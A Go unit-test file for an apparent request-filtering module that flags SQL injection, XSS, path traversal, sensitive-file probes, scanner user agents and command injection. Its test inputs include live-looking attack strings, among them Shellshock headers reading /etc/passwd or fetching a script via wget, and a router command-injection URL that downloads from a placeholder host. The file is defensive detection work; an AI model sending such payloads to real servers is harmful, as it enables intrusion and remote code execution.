package security

import "testing"

func TestCheckRequest(t *testing.T) {
	tests := []struct {
		req  string
		want uint8
	}{
		{"GET / HTTP/1.1", 0},
		{"GET /search?q=union%20select HTTP/1.1", SQLi},
		{"GET /?id=1+UNION++SELECT+1 HTTP/1.1", SQLi},
		{"GET /?id=1' OR '1'='1 HTTP/1.1", SQLi},
		{"GET /?a=sleep(5) HTTP/1.1", SQLi},
		{"GET /?a=sleep() HTTP/1.1", 0},
		{"GET /x?p=%3Cscript%3Ealert(1) HTTP/1.1", XSS},
		{"GET /..%2F..%2Fetc%2Fpasswd HTTP/1.1", Traversal},
		{"GET /%252e%252e%252f%252e%252e%252fwin.ini HTTP/1.1", Traversal},
		{"GET /.env HTTP/1.1", Sensitive},
		{"GET /.git/config HTTP/1.1", Sensitive},
		{"GET /nikto-test HTTP/1.1", Scanner},
		{"GET /../../etc/passwd HTTP/1.1", Traversal},
	}
	for _, tt := range tests {
		if got := CheckRequest(tt.req); got != tt.want {
			t.Errorf("CheckRequest(%q) = %05b, want %05b", tt.req, got, tt.want)
		}
	}
}

func TestBotAndUA(t *testing.T) {
	if !IsBot("Mozilla/5.0 (compatible; Googlebot/2.1)") || IsBot("-") || IsBot("Mozilla/5.0 Chrome/143") {
		t.Error("IsBot misclassified")
	}
	if CheckUA("sqlmap/1.7") != Scanner || CheckUA("Mozilla/5.0") != 0 {
		t.Error("CheckUA misclassified")
	}
}

func TestHeaderInjection(t *testing.T) {
	if CheckReferer("() { ignored; }; echo; /bin/cat /etc/passwd")&CmdInjection == 0 {
		t.Error("shellshock in referer not detected")
	}
	if CheckReferer("https://example.org/page?q=1") != 0 || CheckReferer("-") != 0 {
		t.Error("benign referer flagged")
	}
	if CheckUA("() { :; }; /bin/bash -c \"wget http://x/y.sh\"")&CmdInjection == 0 {
		t.Error("shellshock in UA not detected")
	}
	if CheckUA("curl/8.4.0") != 0 || CheckUA("Mozilla/5.0 (Windows NT 10.0) Chrome/143") != 0 {
		t.Error("benign UA flagged")
	}
	if CheckRequest("GET /cgi-bin/luci/;stok=/locale?country=$(wget%20http://x/s) HTTP/1.1")&CmdInjection == 0 {
		t.Error("command injection in request not detected")
	}
	if CheckRequest("GET /wp-login.php HTTP/1.1") != Probe {
		t.Error("probe not detected")
	}
}
